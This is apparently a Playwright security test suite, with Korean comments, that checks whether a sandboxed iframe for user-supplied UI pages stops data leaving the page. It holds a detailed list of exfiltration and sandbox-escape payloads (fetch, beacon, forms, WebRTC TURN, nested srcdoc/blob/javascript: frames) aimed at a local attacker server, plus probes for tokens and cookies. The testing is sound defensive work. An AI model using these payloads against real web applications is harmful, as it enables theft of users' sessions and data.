import { createSocket } from 'node:dgram';
import { createServer, request, type IncomingMessage, type Server, type ServerResponse } from 'node:http';
import { createServer as createTcpServer, type AddressInfo } from 'node:net';
import { networkInterfaces } from 'node:os';
import { expect, test as base, type Frame, type Page } from '@playwright/test';
import { PAGE_CSP, PAGE_FRAME_CSP } from '../config/csp.ts';

/**
 * UI 페이지 격리 PoC (P-20 §9 1단계, ADR-009 검증). 실제 서버를 띄워 브라우저가 정말 보낸 요청만 센다.
 * - front: `vite preview`(nginx와 같은 CSP) 앞의 프록시. `/api`는 여기서 받아 쿠키를 기록한다. `/control.html`은 CSP 없는 대조군
 * - outside: 공격자 서버 (HTTP·TCP·UDP). 대조군에서는 신호가 오고 격리 프레임에서는 오지 않아야 한다
 */
const PREVIEW_PORT = 4173;
const REFRESH = 'vulnops_refresh=secret-refresh';

interface Outside {
  http: string;
  tcp: number;
  udp: number;
  host: string;
  hits: Set<string>;
}
interface Env {
  front: string;
  apiCalls: { url: string; cookie: string; site: string }[];
  outside: Outside;
}

const listen = async (server: Server | ReturnType<typeof createTcpServer>, host = '0.0.0.0') => {
  await new Promise<void>((done) => server.listen(0, host, done));
  return (server.address() as AddressInfo).port;
};

const lanAddress = () =>
  Object.values(networkInterfaces())
    .flat()
    .find((i) => i && i.family === 'IPv4' && !i.internal)?.address ?? '127.0.0.1';

const test = base.extend<{ env: Env }>({
  env: async ({ baseURL }, provide) => {
    const hits = new Set<string>();
    const apiCalls: Env['apiCalls'] = [];
    const host = lanAddress();

    const outsideHttp = createServer((req, res) => {
      hits.add((req.url ?? '').replace(/^\/leak\//, '').split('?')[0] ?? '');
      if (req.url === '/embed.html') {
        res.setHeader('Content-Type', 'text/html');
        // 플랫폼 화면과 같은 방법으로 연결해 본다. 시작 스크립트가 응답하면 제목이 connected가 된다
        res.end(`<title>waiting</title><iframe sandbox="allow-scripts" src="${front}/pageFrame.html" onload="
          const c = new MessageChannel(); c.port1.onmessage = () => { document.title = 'connected'; };
          document.body.dataset.loaded = '1'; this.contentWindow.postMessage({}, '*', [c.port2]);"></iframe>`);
        return;
      }
      res.setHeader('Access-Control-Allow-Origin', '*');
      res.end('');
    });
    outsideHttp.on('upgrade', (req, socket) => {
      hits.add((req.url ?? '').replace(/^\/leak\//, ''));
      socket.destroy();
    });
    // 연결만으로 신호가 되는 것 (TURN/TCP)
    const turn = createTcpServer((s) => {
      hits.add('webrtc');
      s.on('error', () => undefined).destroy();
    });
    const udp = createSocket('udp4');
    udp.on('message', () => hits.add('webrtc'));
    await new Promise<void>((done) => udp.bind(0, '0.0.0.0', done));

    const frontServer = createServer((req: IncomingMessage, res: ServerResponse) => {
      const url = req.url ?? '';
      if (url.startsWith('/api/')) {
        apiCalls.push({ url, cookie: req.headers.cookie ?? '', site: String(req.headers['sec-fetch-site'] ?? '') });
        res.setHeader('Content-Type', 'application/json');
        res.statusCode = url.includes('refresh') ? 401 : 200;
        res.end(JSON.stringify({ secret: 'api-secret' }));
        return;
      }
      if (url === '/control.html') {
        res.setHeader('Content-Type', 'text/html');
        res.setHeader('Set-Cookie', [`${REFRESH}; HttpOnly; SameSite=Strict; Path=/`, 'readable=1; Path=/']);
        res.end('<!doctype html><body></body>');
        return;
      }
      const upstream = request({ host: 'localhost', port: PREVIEW_PORT, path: url, method: req.method, headers: req.headers }, (r) => {
        res.writeHead(r.statusCode ?? 502, r.headers);
        r.pipe(res);
      });
      upstream.on('error', () => res.destroy());
      req.pipe(upstream);
    });

    const front = `http://localhost:${await listen(frontServer)}`;
    const httpPort = await listen(outsideHttp);
    const outside: Outside = {
      http: `http://127.0.0.1:${httpPort}`,
      tcp: await listen(turn),
      udp: (udp.address() as AddressInfo).port,
      host,
      hits,
    };
    expect(baseURL).toContain(String(PREVIEW_PORT));
    await provide({ front, apiCalls, outside });
    for (const s of [frontServer, outsideHttp]) {
      s.closeAllConnections();
      s.close();
    }
    turn.close();
    udp.close();
  },
});

const wait = (ms: number) => new Promise((done) => setTimeout(done, ms));

/** 세션 쿠키와 저장소 값을 심고 플랫폼 화면(로그인)을 연다 */
async function openPlatform(page: Page, env: Env) {
  await page.goto(`${env.front}/control.html`);
  await page.evaluate(() => localStorage.setItem('token', 'stored-secret'));
  const response = await page.goto(`${env.front}/login`);
  await page.evaluate(() => {
    (window as unknown as { token: string }).token = 'memory-secret';
  });
  return response;
}

/** 부모 화면이 하는 일: 권한 없는 프레임을 만들고 MessagePort로 내용을 넘긴다 */
async function openFrame(page: Page, content: { html?: string; css?: string; script?: string }): Promise<Frame> {
  await page.evaluate(
    (c) =>
      new Promise<void>((done) => {
        const frame = document.createElement('iframe');
        frame.id = 'ui-page';
        frame.setAttribute('sandbox', 'allow-scripts');
        frame.onload = () => {
          frame.onload = null;
          const { port1, port2 } = new MessageChannel();
          port1.onmessage = (e: MessageEvent<{ type?: string }>) => {
            if (e.data.type !== 'ready') return;
            port1.postMessage({ type: 'init', ...c });
            done();
          };
          frame.contentWindow?.postMessage({ type: 'connect' }, '*', [port2]);
        };
        frame.src = '/pageFrame.html';
        document.body.append(frame);
      }),
    content,
  );
  const handle = await page.$('#ui-page');
  const frame = await handle?.contentFrame();
  if (!frame) throw new Error('no frame');
  return frame;
}

const results = async (frame: Frame) => {
  await frame.waitForSelector('#out[data-done]', { state: 'attached' });
  return JSON.parse((await frame.textContent('#out')) ?? '{}') as Record<string, string>;
};

const collect = (body: string) => `(async () => {
  const out = {};
  const probe = async (name, fn) => { try { out[name] = 'OPEN:' + String(await fn()); } catch (e) { out[name] = 'blocked'; } };
  ${body}
  const el = document.createElement('div'); el.id = 'out'; el.textContent = JSON.stringify(out); el.dataset.done = '1';
  document.body.append(el);
})();`;

/** WebRTC로 공격자 서버에 연결하는 코드 (STUN·TURN/UDP·TURN/TCP) */
const rtc = (o: Outside, ctor: string) => `{
  const pc = new (${ctor})({ iceServers: [
    { urls: 'stun:${o.host}:${o.udp}' },
    { urls: ['turn:${o.host}:${o.udp}', 'turn:${o.host}:${o.tcp}?transport=tcp'], username: 'secret', credential: 'x' } ] });
  pc.createDataChannel('x'); pc.createOffer().then((d) => pc.setLocalDescription(d));
}`;

/** 외부 전송 시도. 프레임 이동은 따로 시험한다 (문서가 바뀌므로) */
const leaks = (o: Outside) => `
  const u = (n) => '${o.http}/leak/' + n;
  const add = (tag, props) => { const e = document.createElement(tag); Object.assign(e, props); document.body.append(e); return e; };
  const attempt = (fn) => { try { const r = fn(); if (r && r.catch) r.catch(() => {}); } catch {} };
  attempt(() => fetch(u('fetch'), { mode: 'no-cors' }));
  attempt(() => { const x = new XMLHttpRequest(); x.open('GET', u('xhr')); x.send(); });
  attempt(() => new WebSocket(u('websocket').replace('http', 'ws')));
  attempt(() => new EventSource(u('eventsource')));
  attempt(() => navigator.sendBeacon(u('beacon'), 'x'));
  attempt(() => { new Image().src = u('image'); });
  attempt(() => add('script', { src: u('script') }));
  attempt(() => import(u('import')));
  attempt(() => add('link', { rel: 'stylesheet', href: u('stylesheet') }));
  attempt(() => add('link', { rel: 'prefetch', href: u('prefetch') }));
  attempt(() => add('link', { rel: 'preload', as: 'image', href: u('preload') }));
  attempt(() => add('link', { rel: 'modulepreload', href: u('modulepreload') }));
  attempt(() => add('style', { textContent: '@import url(' + u('cssimport') + '); #bg { background: url(' + u('cssimage') + ') }' }));
  attempt(() => add('div', { id: 'bg', textContent: 'x' }));
  attempt(() => add('iframe', { src: u('iframe') }));
  attempt(() => add('object', { data: u('object') }));
  attempt(() => add('embed', { src: u('embed') }));
  attempt(() => add('video', { src: u('video'), preload: 'auto' }));
  attempt(() => { const t = add('iframe', { name: 'formtarget' }); const f = add('form', { action: u('form'), method: 'post', target: 'formtarget' }); f.submit(); void t; });
  attempt(() => add('a', { href: '#', ping: u('ping') }).click());
  attempt(() => new Worker(URL.createObjectURL(new Blob(["fetch('" + u('worker') + "', { mode: 'no-cors' })"]))));
  attempt(() => add('iframe', { srcdoc: '<img src="' + u('srcdoc') + '">' }));
  attempt(() => window.open(u('popup')));
`;

// preconnect·dns-prefetch는 자동화 브라우저에서 꺼져 있어 여기서 시험할 수 없다 (CSP로 막히지 않음, ADR-009 검증 결과)
const CONTROL_EXPECTED = [
  'beacon', 'cssimage', 'cssimport', 'embed', 'eventsource', 'fetch', 'form', 'iframe', 'image', 'import', 'object',
  'script', 'srcdoc', 'stylesheet', 'video', 'websocket', 'worker', 'xhr',
];

test('응답 헤더: 프레임만 별도 CSP를 받고 플랫폼 화면의 CSP는 그대로다', async ({ page, env }) => {
  const response = await openPlatform(page, env);
  expect(response?.headers()['content-security-policy']).toBe(PAGE_CSP);
  const frameResponse = page.waitForResponse((r) => r.url().endsWith('/pageFrame.html'));
  const frame = await openFrame(page, { html: '<p id="hi">hello</p>', css: '#hi { color: rgb(1, 2, 3) }', script: 'document.title = "ran"' });
  const headers = (await frameResponse).headers();
  expect(headers['content-security-policy']).toBe(PAGE_FRAME_CSP);
  expect(headers['x-frame-options']).toBeUndefined();
  await expect.poll(() => frame.evaluate(() => document.title)).toBe('ran');
  expect(await frame.evaluate(() => getComputedStyle(document.getElementById('hi') as Element).color)).toBe('rgb(1, 2, 3)');
});

test('페이지 스크립트는 토큰·쿠키·저장소·부모 화면에 접근할 수 없다', async ({ page, env }) => {
  await openPlatform(page, env);
  const frame = await openFrame(page, {
    script: collect(`
      out.origin = window.origin;
      await probe('cookie', () => document.cookie);
      await probe('cookieWrite', () => { document.cookie = 'a=1'; });
      await probe('localStorage', () => localStorage.getItem('token'));
      await probe('sessionStorage', () => sessionStorage.length);
      await probe('indexedDB', () => new Promise((ok, no) => { const r = indexedDB.open('x'); r.onsuccess = ok; r.onerror = no; }));
      await probe('caches', () => caches.keys());
      await probe('parentDom', () => parent.document.body.innerHTML);
      await probe('parentToken', () => parent.token);
      await probe('topDom', () => top.document.title);
      await probe('parentStorage', () => parent.localStorage.getItem('token'));
      await probe('topNavigate', () => { top.location.href = '${env.outside.http}/leak/top'; });
      await probe('serviceWorker', () => navigator.serviceWorker.register('/pageFrame.js'));
    `),
  });
  const { origin, ...rest } = await results(frame);
  // 이동 시도 자체는 예외가 나지 않을 수 있어 아래에서 주소로 확인한다
  delete rest['topNavigate'];
  expect(origin).toBe('null');
  expect(Object.entries(rest).filter(([, v]) => v !== 'blocked')).toEqual([]);
  await wait(500);
  expect(page.url()).toBe(`${env.front}/login`);
  expect([...env.outside.hits]).not.toContain('top');
});

test('대조군: 격리하지 않은 화면에서는 같은 코드가 외부에 전송된다', async ({ page, env }) => {
  await page.goto(`${env.front}/control.html`);
  await page.evaluate(`{ ${leaks(env.outside)} }`);
  await page.evaluate(`{ ${rtc(env.outside, 'RTCPeerConnection')} }`);
  await expect.poll(() => [...env.outside.hits], { timeout: 10_000 }).toEqual(expect.arrayContaining([...CONTROL_EXPECTED, 'webrtc']));
});

test('격리 프레임에서는 네트워크·리소스·폼으로 외부에 전송할 수 없다', async ({ page, env }) => {
  await openPlatform(page, env);
  const frame = await openFrame(page, { script: collect(leaks(env.outside)) });
  await results(frame);
  await wait(3_000);
  expect([...env.outside.hits]).toEqual([]);
});

for (const [name, navigate] of Object.entries({
  location: (url: string) => `location.href = '${url}';`,
  metaRefresh: (url: string) => `const m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=${url}'; document.head.append(m);`,
  link: (url: string) => `const a = document.createElement('a'); a.href = '${url}'; document.body.append(a); a.click();`,
})) {
  test(`프레임 이동(${name})으로 외부에 전송할 수 없다`, async ({ page, env }) => {
    await openPlatform(page, env);
    await openFrame(page, { script: navigate(`${env.outside.http}/leak/nav`) });
    await wait(2_000);
    expect([...env.outside.hits]).toEqual([]);
  });
}

/** 중첩 프레임을 만들어 WebRTC를 되살리는 시도. 각 값은 프레임에서 실행할 코드 */
const rtcEscapes = (o: Outside): Record<string, string> => {
  const code = rtc(o, 'RTCPeerConnection').replace(/\s+/g, ' ');
  const lit = (v: string) => JSON.stringify(v).replace(/<\//g, '<\\/');
  const inline = lit(`<script>${code}</script>`);
  const add = (props: string, after = '') => `const f = document.createElement('iframe'); ${props}; document.body.append(f); ${after}`;
  return {
    direct: code,
    webkit: rtc(o, 'webkitRTCPeerConnection'),
    srcdoc: add(`f.srcdoc = ${inline}`),
    srcdocHandler: add(`f.srcdoc = ${lit(`<img src=x onerror="${code}">`)}`),
    srcdocMarkup: `document.body.insertAdjacentHTML('beforeend', '<iframe srcdoc="' + ${inline}.replaceAll('"', '&quot;') + '"></iframe>');`,
    javascriptUrl: add(`f.src = ${lit(`javascript:(() => ${code})()`)}`),
    dataUrl: add(`f.src = 'data:text/html,' + encodeURIComponent(${inline})`),
    blobUrl: add(`f.src = URL.createObjectURL(new Blob([${inline}], { type: 'text/html' }))`),
    blankFrame: add('', `{ const C = f.contentWindow.RTCPeerConnection; ${rtc(o, 'C')} }`),
    allowSameOrigin: add(`f.sandbox = 'allow-scripts allow-same-origin'`, `{ const C = f.contentWindow.RTCPeerConnection; ${rtc(o, 'C')} }`),
    childEval: add(`f.srcdoc = '<p>'; f.onload = () => f.contentWindow.eval(${lit(code)})`),
    // 허용된 시작 스크립트를 중첩 프레임에서 다시 실행해 코드를 넘긴다 (그 안에서도 WebRTC는 지워진다)
    nestedStart: add(
      `f.srcdoc = '<style id="page-style"></style>' + document.querySelector('script').outerHTML; f.onload = () => {
        const { port1, port2 } = new MessageChannel();
        port1.onmessage = (e) => {
          if (e.data.type === 'ready') port1.postMessage({ type: 'init', script: ${lit(`parent.postMessage('nested:' + typeof RTCPeerConnection, '*'); ${code}`)} });
        };
        f.contentWindow.postMessage({}, '*', [port2]);
      }`,
    ),
  };
};

test('프레임에서 WebRTC로 외부에 연결할 수 없다 (중첩 프레임으로 되살리기 포함)', async ({ page, env }) => {
  test.setTimeout(90_000);
  const leaked: string[] = [];
  for (const [name, code] of Object.entries(rtcEscapes(env.outside))) {
    await openPlatform(page, env);
    const frame = await openFrame(page, {
      script: `document.title = 'ran'; addEventListener('message', (e) => { document.body.dataset.message = e.data; }); { ${code} }`,
    });
    await expect.poll(() => frame.evaluate(() => document.title)).toBe('ran');
    // 이 경로는 중첩 프레임의 코드가 실제로 실행되므로 실행 여부도 확인한다
    if (name === 'nestedStart') await expect.poll(() => frame.evaluate(() => document.body.dataset['message'])).toBe('nested:undefined');
    await wait(2_000);
    if (env.outside.hits.delete('webrtc')) leaked.push(name);
  }
  expect(leaked).toEqual([]);
  expect([...env.outside.hits]).toEqual([]);
});

test('HTML에 넣은 script·이벤트 속성·javascript: 링크는 실행되지 않는다 (스크립트 필드에서만 실행)', async ({ page, env }) => {
  await openPlatform(page, env);
  const frame = await openFrame(page, {
    html: `<script>window.bad = 1</script><img src="x" onerror="window.bad = 1"><button onclick="window.bad = 1">b</button><a href="javascript:window.bad = 1">a</a>`,
    script: `
      const s = document.createElement('script'); s.textContent = 'window.bad = 1'; document.body.append(s);
      document.querySelector('button').addEventListener('click', () => { window.good = 1; });`,
  });
  await frame.click('button');
  await frame.click('a');
  await wait(300);
  expect(await frame.evaluate(() => [(window as { good?: number }).good, (window as { bad?: number }).bad])).toEqual([1, undefined]);
});

test('프레임이 같은 출처 API로 이동해도 세션 쿠키가 전송되지 않고 내용을 읽을 수 없다', async ({ page, env }) => {
  await openPlatform(page, env);
  // 대조군: 플랫폼 화면의 요청에는 쿠키가 붙는다
  await page.evaluate(() => fetch('/api/control'));
  expect(env.apiCalls.find((c) => c.url === '/api/control')?.cookie).toContain(REFRESH);
  await openFrame(page, { script: "location.href = '/api/v1/table/sys_user';" });
  await expect.poll(() => env.apiCalls.some((c) => c.url === '/api/v1/table/sys_user')).toBe(true);
  expect(env.apiCalls.find((c) => c.url === '/api/v1/table/sys_user')?.cookie).not.toContain(REFRESH);
  // 이동한 뒤에는 페이지 스크립트가 남지 않고, 같은 출처 화면도 이 문서를 읽을 수 없다
  expect(await page.evaluate(() => (document.querySelector('#ui-page') as HTMLIFrameElement).contentDocument)).toBeNull();
});

test('프레임 파일을 직접 열거나 다른 사이트가 넣어도 내용을 실행하지 않는다', async ({ page, context, env }) => {
  await openPlatform(page, env);
  await page.goto(`${env.front}/pageFrame.html`);
  expect(await page.evaluate(() => window.origin)).toBe('null');
  await page.evaluate(() => {
    const { port1, port2 } = new MessageChannel();
    window.postMessage({ type: 'connect' }, '*', [port2]);
    port1.postMessage({ type: 'init', script: 'document.title = "ran"' });
  });
  await wait(300);
  expect(await page.title()).toBe('Page');
  // frame-ancestors 'self'
  const other = await context.newPage();
  await other.goto(`${env.outside.http}/embed.html`);
  await wait(1_000);
  expect(await other.title()).toBe('waiting');
});

test('무한 반복 스크립트: 영향 범위를 기록하고 다른 탭은 계속 쓸 수 있다', async ({ page, context, env }, info) => {
  await openPlatform(page, env);
  const other = await context.newPage();
  await openPlatform(other, env);
  await openFrame(page, { script: 'setTimeout(() => { for (;;) {} }, 200);' });
  await wait(1_000);
  const alive = (p: Page) => Promise.race([p.evaluate(() => 1 + 1).then(() => true), wait(3_000).then(() => false)]);
  const parentAlive = await alive(page);
  const removed = parentAlive && (await page.evaluate(() => (document.querySelector('#ui-page')?.remove(), true)));
  const otherAlive = await alive(other);
  info.annotations.push({ type: 'infinite-loop', description: JSON.stringify({ parentAlive, removed, otherAlive }) });
  console.log('infinite-loop', info.project.name, { parentAlive, removed, otherAlive });
  expect(otherAlive).toBe(true);
});
